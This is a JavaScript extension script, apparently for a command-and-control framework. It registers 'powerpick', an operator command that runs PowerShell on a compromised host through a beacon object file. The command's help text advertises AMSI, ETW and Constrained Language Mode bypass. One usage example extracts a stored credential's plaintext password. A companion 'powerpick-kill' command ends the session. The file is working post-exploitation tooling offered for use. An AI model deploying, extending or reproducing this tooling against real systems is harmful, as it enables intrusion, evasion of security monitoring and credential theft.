var cmd_powerpick = ax.create_command(
    "powerpick",
    "Execute PowerShell inline with persistent runspace (no powershell.exe).\n" +
    "  First call loads CLR + creates runspace. Subsequent calls reuse it.\n" +
    "  State (variables, modules) persists between commands.\n" +
    "  Includes AMSI, ETW, and CLM bypass.",
    'powerpick whoami\n' +
    'powerpick $x = Get-Process; $x.Count\n' +
    'powerpick $cred = Import-Clixml -Path \'c:\\path\\service.xml\'; $cred.GetNetworkCredential().Password'
);

cmd_powerpick.addArgString("command", "PowerShell command to execute", "");
cmd_powerpick.addArgBool("--async", "Run BOF asynchronously");

cmd_powerpick.setPreHook(function(id, cmdline, parsed_json, ...parsed_lines) {
    let command = parsed_json["command"];
    if (!command || command.length === 0) throw new Error("No command specified");

    let bridge_path = ax.script_dir() + "_bin/PowerPickBridge.dll";
    let bridge_content = ax.file_read(bridge_path);
    if (!bridge_content || bridge_content.byteLength === 0) {
        throw new Error("PowerPickBridge.dll not found. Run 'make' in Execution-BOF.");
    }

    let async = parsed_json["--async"] ? "-a " : "";
    let bof_params = ax.bof_pack("int,bytes,cstr", [0, bridge_content, command]);
    let bof_path = ax.script_dir() + "_bin/powerpick." + ax.arch(id) + ".o";

    ax.execute_alias(id, cmdline, `execute bof ${async}"${bof_path}" ${bof_params}`, "Task: inline PowerShell");
});

var cmd_powerpick_kill = ax.create_command(
    "powerpick-kill",
    "Tear down persistent PowerShell runspace and free resources",
    "powerpick-kill"
);

cmd_powerpick_kill.setPreHook(function(id, cmdline, parsed_json, ...parsed_lines) {
    let bof_params = ax.bof_pack("int", [1]);
    let bof_path = ax.script_dir() + "_bin/powerpick." + ax.arch(id) + ".o";

    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "Task: kill PowerPick");
});
